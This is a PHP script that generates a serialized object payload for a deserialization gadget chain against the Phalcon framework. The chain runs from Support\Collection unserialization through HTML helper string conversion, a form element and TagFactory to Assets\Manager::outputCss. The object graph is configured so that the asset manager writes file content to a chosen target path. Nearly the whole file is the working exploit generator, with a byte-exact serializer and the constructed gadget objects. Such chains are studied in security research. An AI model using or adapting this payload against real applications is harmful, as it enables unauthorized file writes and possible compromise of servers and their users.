<?php
/**
 * PHP deserialization-chain payload generator
 * project: phalcon  chain: fw-helper-concat-assets-output
 * chain: Support\Collection::__unserialize (data["type"] assigned to ?string property => coercive __toString) → Collection::__unserialize type-coercion -> Html\Helper\Ul (AbstractList)::__toString -> AbstractHelper::renderArrayElements (item[2] concat) -> Forms Element -> TagFactory → Assets\Manager::outputC
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-helper-concat-assets-output.php > payload.ser
 */

namespace Phalcon\Support {

}

namespace Phalcon\Html\Helper {

}

namespace Phalcon\Forms\Element {

}

namespace Phalcon\Html {

}

namespace Phalcon\Assets {

}

namespace Phalcon\Assets\Filters {

}

namespace Phalcon\Html\Escaper {

}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v24 = new SOBJ('Phalcon\\Assets\\Asset', ["\x00*\x00type" => "css", "\x00*\x00path" => "", "\x00*\x00sourcePath" => "/data/phpggc-hunt/projects/phalcon/exh/proof/fw-helper-concat-assets-output.fw.src", "\x00*\x00targetPath" => "", "\x00*\x00targetUri" => "", "\x00*\x00isLocal" => true, "\x00*\x00filter" => true, "\x00*\x00attributes" => [], "\x00*\x00version" => null, "\x00*\x00isAutoVersion" => false]);
$v36 = new SOBJ('Phalcon\\Assets\\Filters\\None', []);
$v22 = new SOBJ('Phalcon\\Assets\\Collection', ["\x00*\x00assets" => [0 => $v24], "\x00*\x00filters" => [0 => $v36], "\x00*\x00join" => false, "\x00*\x00targetPath" => "/data/phpggc-hunt/projects/phalcon/exh/proof/fw-helper-concat-assets-output.fw.out", "\x00*\x00sourcePath" => "", "\x00*\x00targetUri" => "", "\x00*\x00prefix" => "", "\x00*\x00attributes" => [], "\x00*\x00codes" => [], "\x00*\x00autoVersion" => false, "\x00*\x00targetIsLocal" => true, "\x00*\x00version" => ""]);
$v20 = new SOBJ('Phalcon\\Assets\\Manager', ["\x00*\x00collections" => ["css" => $v22], "\x00*\x00implicitOutput" => false, "\x00*\x00options" => []]);
$v17 = new SOBJ('Phalcon\\Html\\TagFactory', ["\x00*\x00factories" => ["inputText" => [0 => $v20, 1 => "outputCss"]], "\x00*\x00instances" => []]);
$v12 = new SOBJ('Phalcon\\Forms\\Element\\Text', ["\x00*\x00name" => "probe", "\x00*\x00method" => "inputText", "\x00*\x00value" => null, "\x00*\x00form" => null, "\x00*\x00tagFactory" => $v17, "\x00*\x00attributes" => [], "\x00*\x00filters" => [], "\x00*\x00options" => [], "\x00*\x00validators" => []]);
$v60 = new SOBJ('Phalcon\\Html\\Escaper\\AttributeEscaper', []);
$v61 = new SOBJ('Phalcon\\Html\\Escaper\\CssEscaper', []);
$v62 = new SOBJ('Phalcon\\Html\\Escaper\\HtmlEscaper', []);
$v63 = new SOBJ('Phalcon\\Html\\Escaper\\JsEscaper', []);
$v64 = new SOBJ('Phalcon\\Html\\Escaper\\UrlEscaper', []);
$v59 = new SOBJ('Phalcon\\Html\\Escaper', ["\x00*\x00attributeEscaper" => $v60, "\x00*\x00cssEscaper" => $v61, "\x00*\x00htmlEscaper" => $v62, "\x00*\x00jsEscaper" => $v63, "\x00*\x00urlEscaper" => $v64]);
$v3 = new SOBJ('Phalcon\\Html\\Helper\\Ul', ["\x00*\x00store" => [0 => [0 => "renderFullElement", 1 => [0 => "x", 1 => "text", 2 => [], 3 => true], 2 => $v12]], "\x00*\x00attributes" => [], "\x00*\x00delimiter" => "\x0A", "\x00*\x00indent" => "", "\x00*\x00indentLevel" => 1, "\x00*\x00escaper" => $v59, "\x00*\x00doctype" => null, "\x00*\x00elementTag" => "li"]);
$v1 = new SOBJ('Phalcon\\Support\\Collection', ["data" => [], "type" => $v3]);

echo hunt_ws($v1);
}
